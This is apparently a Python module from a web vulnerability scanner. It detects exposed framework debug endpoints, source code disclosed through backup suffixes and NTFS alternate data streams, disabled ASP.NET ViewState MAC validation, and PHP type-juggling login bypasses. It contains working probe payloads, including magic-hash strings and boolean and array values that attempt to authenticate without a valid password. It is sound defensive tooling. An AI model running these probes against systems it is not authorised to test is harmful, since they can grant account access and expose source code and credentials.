"""Framework-aware checks: debug portals, backup source disclosure, ViewState MAC, PHP type juggling."""

from __future__ import annotations

import re
from urllib.parse import urljoin, urlparse

from .. import payloads as payload_lib
from ..models import Finding
from .base import Check, DiscoveredEndpoint, ScanContext, register

DEBUG_ENDPOINTS: tuple[tuple[str, str, str, str, str, tuple[str, ...]], ...] = (
    # (path, framework, title, severity, cwe, body markers that must all be present)
    ("/debug/pprof/", "Go", "Go pprof profiling index exposed", "high", "CWE-215", ("types of profiles available",)),
    ("/debug/vars", "Go", "Go expvar variables exposed", "medium", "CWE-215", ("memstats", "cmdline")),
    ("/rails/info/routes", "Ruby on Rails", "Rails development route table exposed", "medium", "CWE-215", ("http verb", "controller#action")),
    ("/rails/info/properties", "Ruby on Rails", "Rails environment properties exposed", "high", "CWE-215", ("rails version", "ruby version")),
    ("/_ignition/health-check", "Laravel", "Laravel Ignition health-check endpoint exposed", "high", "CWE-215", ("can_execute_commands",)),
    ("/_debugbar/open", "Laravel", "Laravel Debugbar open-handler exposed", "medium", "CWE-215", ("__meta",)),
    ("/actuator", "Spring Boot", "Spring Boot Actuator index exposed", "medium", "CWE-215", ("_links", "self")),
    ("/actuator/mappings", "Spring Boot", "Spring Boot Actuator mappings exposed", "high", "CWE-215", ("dispatcherservlets",)),
    ("/jolokia/version", "Jolokia (Java)", "Jolokia JMX agent exposed", "high", "CWE-215", ("protocol", "agent")),
)


@register
class FrameworkDebugCheck(Check):
    name = "framework_debug"
    bug_class = "exposure.framework_debug"
    risk = "safe"
    description = "Framework debug/profiling endpoints exposed (Go pprof, Rails info, Laravel Ignition/Debugbar, Spring Actuator, Jolokia)"

    def run(self, ctx: ScanContext) -> list[Finding]:
        origin = ctx.client.origin(ctx.base_url)
        findings: list[Finding] = []
        for path, framework, title, severity, cwe, markers in DEBUG_ENDPOINTS:
            url = urljoin(origin + "/", path.lstrip("/"))
            resp = ctx.client.get(url)
            if not (200 <= resp.status < 300):
                continue
            low = resp.body.lower()
            if not all(m in low for m in markers):
                continue
            findings.append(
                Finding(
                    title=title,
                    bug_class=self.bug_class,
                    severity=severity,
                    url=url,
                    method="GET",
                    confidence="confirmed",
                    description=f"{framework} answered GET {path} without authentication, exposing internal debug or profiling data.",
                    impact=(
                        "Attackers can map routes, read configuration and environment values, profile running "
                        "processes or download heap data, which speeds up targeted exploitation."
                    ),
                    remediation="Disable debug/profiling endpoints in production or bind them to localhost and require operator authentication.",
                    cwe=cwe,
                    cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N",
                    evidence=[resp.evidence(f"GET {path} matched markers: {', '.join(markers)}")],
                    tags=["framework_debug", "info_disclosure", framework.lower()],
                )
            )
        return findings


SCRIPT_LANGUAGES: dict[str, str] = {
    ".php": "PHP", ".phtml": "PHP", ".php5": "PHP", ".phps": "PHP",
    ".asp": "Classic ASP", ".asa": "Classic ASP",
    ".aspx": "ASP.NET", ".ashx": "ASP.NET", ".asmx": "ASP.NET",
    ".py": "Python", ".rb": "Ruby", ".jsp": "JSP", ".jspx": "JSP",
    ".cgi": "Perl/CGI", ".pl": "Perl/CGI",
}

SOURCE_VARIANTS: dict[str, tuple[str, ...]] = {
    "php": ("~", ".bak", ".old", ".orig", ".swp", ".save", ".phps", ".txt"),
    "asp": ("~", ".bak", ".old", ".orig", "::$DATA"),
    "aspx": ("~", ".bak", ".old", "::$DATA"),
    "other": ("~", ".bak", ".old", ".orig"),
}

SOURCE_MARKERS: dict[str, tuple[str, ...]] = {
    "php": ("<?php", "<?="),
    "asp": ("<%@ language", "response.write", "server.createobject", "adodb.connection", "dim "),
    "aspx": ("<%@ page", "using system;", "page_load", "<asp:"),
    "python": ("#!/usr/bin/env python", "import os", "import sys", "from flask", "from django", "def "),
    "ruby": ("require '", 'require "', "applicationcontroller", "rails.application", "params.require("),
    "jsp": ("<%@ page", "<%@ taglib", "<jsp:"),
    "perl": ("#!/usr/bin/perl", "use strict;", "use warnings;"),
}

_EXT_FAMILY: dict[str, str] = {
    ".php": "php", ".phtml": "php", ".php5": "php", ".phps": "php",
    ".asp": "asp", ".asa": "asp",
    ".aspx": "aspx", ".ashx": "aspx", ".asmx": "aspx",
    ".py": "python", ".rb": "ruby", ".jsp": "jsp", ".jspx": "jsp",
    ".cgi": "perl", ".pl": "perl",
}

FALLBACK_SCRIPTS = ("index.php", "index.asp", "index.aspx", "app.py", "config.rb")


def _script_targets(ctx: ScanContext) -> list[str]:
    targets: list[str] = []
    candidates = list(ctx.discovery.pages) + [ep.url for ep in ctx.discovery.endpoints]
    for url in candidates:
        clean = url.split("?", 1)[0].split("#", 1)[0]
        ext = urlparse(clean).path.rsplit(".", 1)[-1].lower() if "." in urlparse(clean).path else ""
        if f".{ext}" in SCRIPT_LANGUAGES and clean not in targets:
            targets.append(clean)
    if not targets:
        origin = ctx.client.origin(ctx.base_url)
        targets = [urljoin(origin + "/", p) for p in FALLBACK_SCRIPTS]
    return targets[:12]


@register
class SourceDisclosureCheck(Check):
    name = "source_disclosure"
    bug_class = "exposure.source_disclosure"
    risk = "active"
    description = "Server-side script source disclosed through backup suffixes (~, .bak, .old, .swp, .phps, .txt) and NTFS ADS (::$DATA)"

    def run(self, ctx: ScanContext) -> list[Finding]:
        findings: list[Finding] = []
        for script_url in _script_targets(ctx):
            path = urlparse(script_url).path
            ext = "." + path.rsplit(".", 1)[-1].lower() if "." in path else ""
            family = _EXT_FAMILY.get(ext)
            if family is None:
                continue
            variants = SOURCE_VARIANTS["php" if family == "php" else "asp" if family == "asp" else "aspx" if family == "aspx" else "other"]
            markers = SOURCE_MARKERS[family]
            for suffix in variants:
                probe_url = script_url + suffix
                resp = ctx.client.get(probe_url)
                if not (200 <= resp.status < 300) or not resp.body.strip():
                    continue
                low = resp.body.lower()
                marker = next((m for m in markers if m in low), None)
                if marker is None:
                    continue
                language = SCRIPT_LANGUAGES.get(ext, family)
                findings.append(
                    Finding(
                        title=f"{language} source code disclosed at backup path '{urlparse(probe_url).path}'",
                        bug_class=self.bug_class,
                        severity="high",
                        url=probe_url,
                        method="GET",
                        parameter="path",
                        confidence="confirmed",
                        description=(
                            f"Appending '{suffix}' to {path} returned the unparsed {language} source file "
                            f"(matched source marker {marker!r})."
                        ),
                        impact="Discloses credentials, database connection strings, business logic and hidden endpoints, often leading to full compromise.",
                        remediation="Remove editor backups and temporary copies from the web root and block backup extensions at the server.",
                        cwe="CWE-540",
                        cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N",
                        evidence=[resp.evidence(f"backup suffix: {suffix}")],
                        tags=["source_disclosure", "info_disclosure", language.lower()],
                    )
                )
                break
        return findings


_HIDDEN_INPUT = re.compile(r"<input\b[^>]*>", re.I)
_ATTR = re.compile(r'([\w-]+)\s*=\s*["\']([^"\']*)["\']')
_VIEWSTATE_MAC_MARKERS = (
    "validation of viewstate mac failed",
    "viewstateexception",
    "failed to load viewstate",
    "viewstate mac",
)


def _hidden_fields(body: str) -> dict[str, str]:
    fields: dict[str, str] = {}
    for tag in _HIDDEN_INPUT.findall(body):
        attrs = {k.lower(): v for k, v in _ATTR.findall(tag)}
        name = attrs.get("name", "")
        if name.startswith("__"):
            fields[name] = attrs.get("value", "")
    return fields


def _form_action(body: str, page_url: str) -> str:
    m = re.search(r"<form\b[^>]*action\s*=\s*[\"']([^\"']*)[\"']", body, re.I)
    action = m.group(1) if m else ""
    return urljoin(page_url, action) if action else page_url


@register
class ViewStateCheck(Check):
    name = "viewstate"
    bug_class = "misconfig.viewstate_mac"
    risk = "active"
    description = "ASP.NET ViewState MAC validation disabled (tampered __VIEWSTATE accepted without a MAC error)"

    def run(self, ctx: ScanContext) -> list[Finding]:
        findings: list[Finding] = []
        urls: list[str] = []
        for url in [ctx.base_url] + list(ctx.discovery.pages):
            clean = url.split("#", 1)[0]
            if clean not in urls:
                urls.append(clean)
        for page_url in urls[:15]:
            resp = ctx.client.get(page_url)
            if not (200 <= resp.status < 300) or "__viewstate" not in resp.body.lower():
                continue
            fields = _hidden_fields(resp.body)
            token = fields.get("__VIEWSTATE", "")
            if not token or len(token) < 8:
                continue
            action_url = _form_action(resp.body, page_url)
            tampered = token[:4] + ("A" if token[4] != "A" else "B") + token[5:]
            fields["__VIEWSTATE"] = tampered
            check_resp = ctx.client.post_form(action_url, fields)
            low = check_resp.body.lower()
            if any(m in low for m in _VIEWSTATE_MAC_MARKERS):
                continue
            if not (200 <= check_resp.status < 300):
                continue
            findings.append(
                Finding(
                    title="ASP.NET ViewState MAC validation appears disabled",
                    bug_class=self.bug_class,
                    severity="high",
                    url=action_url,
                    method="POST",
                    parameter="__VIEWSTATE",
                    confidence="likely",
                    description=(
                        f"POSTing a tampered __VIEWSTATE value to {urlparse(action_url).path} returned HTTP "
                        f"{check_resp.status} without the expected 'Validation of viewstate MAC failed' error."
                    ),
                    impact="Without MAC validation an attacker can forge serialized ViewState payloads, leading to remote code execution or authentication bypass.",
                    remediation="Enable ViewState MAC validation (EnableViewStateMac=true), rotate the machineKey and never trust client-side ViewState.",
                    cwe="CWE-345",
                    cvss_vector="CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H",
                    evidence=[resp.evidence("baseline page with __VIEWSTATE"), check_resp.evidence("tampered __VIEWSTATE accepted")],
                    tags=["viewstate", "aspnet", "misconfig"],
                )
            )
        return findings


_PASSWORD_FIELD_HINTS = ("password", "passwd", "pass", "pwd", "secret")
_USER_FIELD_HINTS = ("username", "user", "email", "login", "account")
FORM_JUGGLE_VALUES = (
    "0",
    "240610708",
    "QNKCDZO",
    "aabg7XSs",
    "0e462097431906509019562988736854",
    "0e830400451993494058024219903391",
    "true",
    "[]",
)
JSON_JUGGLE_VALUES: tuple[object, ...] = (
    True,
    False,
    0,
    1,
    [],
    ["x"],
    "0",
    "0e462097431906509019562988736854",
    "240610708",
    "QNKCDZO",
    None,
)
_AUTH_ERROR_MARKERS = ("invalid", "incorrect", "denied", "unauthorized", '"error"', "failed", "forbidden")


def _first_field(fields, hints: tuple[str, ...], default: str) -> str:
    for name in fields:
        if any(h in str(name).lower() for h in hints):
            return str(name)
    return default


def _auth_bypass(resp, baseline) -> bool:
    if resp.status == 0 or resp.status >= 400:
        return False
    low = resp.body.lower()
    if any(m in low for m in _AUTH_ERROR_MARKERS):
        return False
    if baseline.status >= 400:
        return True
    return resp.body != baseline.body


@register
class TypeJugglingCheck(Check):
    name = "type_juggling"
    bug_class = "auth.type_juggling"
    risk = "active"
    description = "PHP type juggling / loose comparison login bypass (magic hashes, booleans, zero, array parameters)"

    def run(self, ctx: ScanContext) -> list[Finding]:
        findings: list[Finding] = []
        login = ctx.recipe.get("login") if isinstance(ctx.recipe.get("login"), dict) else {}
        valid_user = str(login.get("valid_username") or "admin")
        wrong_password = str(login.get("wrong_password") or "wrong-password-ombh")
        seen: set[str] = set()

        for ep in self._targets(ctx, login):
            key = f"{ep.method} {ep.url}"
            if key in seen:
                continue
            seen.add(key)
            user_field = _first_field(ep.form_fields, _USER_FIELD_HINTS, "username")
            pass_field = _first_field(ep.form_fields, _PASSWORD_FIELD_HINTS, "")
            if not pass_field:
                continue
            if ep.source == "json":
                finding = self._probe_json(ctx, ep, user_field, pass_field, valid_user, wrong_password)
            else:
                finding = self._probe_form(ctx, ep, user_field, pass_field, valid_user, wrong_password)
            if finding is not None:
                findings.append(finding)
        return findings

    def _targets(self, ctx: ScanContext, login: dict) -> list[DiscoveredEndpoint]:
        targets: list[DiscoveredEndpoint] = []
        if login.get("url"):
            base = ctx.client.origin(ctx.base_url)
            url = urljoin(base + "/", str(login["url"]).lstrip("/"))
            fields = login.get("json") if isinstance(login.get("json"), dict) else {}
            body = {str(k): ("test" if not isinstance(v, str) else v) for k, v in fields.items()} or {"username": "", "password": ""}
            targets.append(DiscoveredEndpoint(method="POST", url=url, params=list(body), form_fields=body, source="json"))
        for ep in ctx.discovery.endpoints:
            if ep.method != "POST" or not ep.form_fields:
                continue
            if not any(any(h in str(name).lower() for h in _PASSWORD_FIELD_HINTS) for name in ep.form_fields):
                continue
            targets.append(ep)
        return targets

    def _probe_form(self, ctx, ep, user_field, pass_field, valid_user, wrong_password):
        base_fields = {k: "test" for k in ep.form_fields}
        base_fields[user_field] = valid_user
        base_fields[pass_field] = wrong_password
        baseline = ctx.client.post_form(ep.url, base_fields)
        if baseline.status == 0:
            return None
        if baseline.status < 400 and not any(m in baseline.body.lower() for m in _AUTH_ERROR_MARKERS):
            return None
        attempts: list[tuple[str, dict[str, str]]] = [(f"array parameter '{pass_field}[]'", {**base_fields, f"{pass_field}[]": "x"})]
        payloads = list(FORM_JUGGLE_VALUES)
        for extra in payload_lib.get_payloads("php.type_juggling", limit=20):
            if extra not in payloads and len(extra) <= 64:
                payloads.append(extra)
        for value in payloads:
            attempts.append((f"value {value!r}", {**base_fields, pass_field: value}))
        for label, fields in attempts:
            resp = ctx.client.post_form(ep.url, fields)
            if not _auth_bypass(resp, baseline):
                continue
            return self._finding(ep.url, pass_field, label, resp, baseline)
        return None

    def _probe_json(self, ctx, ep, user_field, pass_field, valid_user, wrong_password):
        base_body = dict(ep.form_fields)
        base_body[user_field] = valid_user
        baseline = ctx.client.post_json(ep.url, {**base_body, pass_field: wrong_password})
        if baseline.status == 0:
            return None
        if baseline.status < 400 and not any(m in baseline.body.lower() for m in _AUTH_ERROR_MARKERS):
            return None
        for value in JSON_JUGGLE_VALUES:
            resp = ctx.client.post_json(ep.url, {**base_body, pass_field: value})
            if not _auth_bypass(resp, baseline):
                continue
            return self._finding(ep.url, pass_field, f"JSON value {value!r}", resp, baseline)
        return None

    def _finding(self, url, pass_field, label, resp, baseline) -> Finding:
        return Finding(
            title=f"PHP type juggling bypasses login on {urlparse(url).path} via '{pass_field}'",
            bug_class=self.bug_class,
            severity="critical",
            url=url,
            method="POST",
            parameter=pass_field,
            confidence="confirmed",
            description=(
                f"Sending {label} for '{pass_field}' authenticated successfully while an invalid password was rejected "
                f"(baseline HTTP {baseline.status}, bypass HTTP {resp.status})."
            ),
            impact="An attacker can log in as another user without knowing the password, gaining full account access.",
            remediation="Use strict comparison (===) and hash_equals(), enforce scalar types on credentials and never compare hashes loosely.",
            cwe="CWE-843",
            cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N",
            evidence=[baseline.evidence("baseline wrong password"), resp.evidence(f"type juggling bypass: {label}")],
            tags=["type_juggling", "php", "authentication"],
        )
